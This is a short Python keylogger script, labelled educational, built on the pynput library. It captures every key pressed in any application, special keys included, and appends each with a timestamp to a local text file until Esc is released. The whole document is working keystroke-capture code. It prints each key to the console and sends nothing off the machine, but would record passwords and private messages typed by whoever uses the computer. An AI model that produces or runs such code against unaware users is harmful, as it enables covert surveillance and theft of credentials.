# simple-keylogger
from pynput import keyboard
import datetime
import os

# --- Configuration ---
LOG_FILE = "keylog.txt"
KEY_RELEASE_TO_STOP = keyboard.Key.esc # Press 'Esc' to stop the keylogger
# You might need specific permissions, especially on Linux/macOS
# On Linux, you might need to run with sudo or configure udev rules.
# On macOS, you need to grant accessibility permissions.


def on_press(key):
    """Callback function when a key is pressed."""
    try:
        # For alphanumeric keys, `key.char` will give the character
        # We also want to record the timestamp.
        log_entry = f"[{datetime.datetime.now()}] - Key pressed: '{key.char}'\n"
        print(f"Logged: {key.char}") # For immediate feedback in console
    except AttributeError:
        # For special keys (e.g., Space, Enter, Shift, Ctrl, Alt)
        # `key` itself is the object representing the special key
        log_entry = f"[{datetime.datetime.now()}] - Special key pressed: {key}\n"
        print(f"Logged: {key}") # For immediate feedback in console
    
    # Write the log entry to the file
    with open(LOG_FILE, "a") as f:
        f.write(log_entry)

def on_release(key):
    """Callback function when a key is released."""
    print(f"Key released: {key}")
    # If the configured 'stop' key is released, stop the listener
    if key == KEY_RELEASE_TO_STOP:
        print(f"\n{KEY_RELEASE_TO_STOP} pressed, stopping keylogger.")
        return False # This stops the listener

def main():
    """Main function to start the keylogger."""
    print("--- Simple Keylogger (Educational) ---")
    print(f"Logging keystrokes to: {os.path.abspath(LOG_FILE)}")
    print(f"Press '{KEY_RELEASE_TO_STOP.name.upper()}' to stop the keylogger.")
    print("Starting keylogger... (Switch to another application to log keys)")

    # Create and start the keyboard listener
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join() # Blocks the main thread, keeping the listener active

    print("\nKeylogger stopped.")

if __name__ == '__main__':
    main()
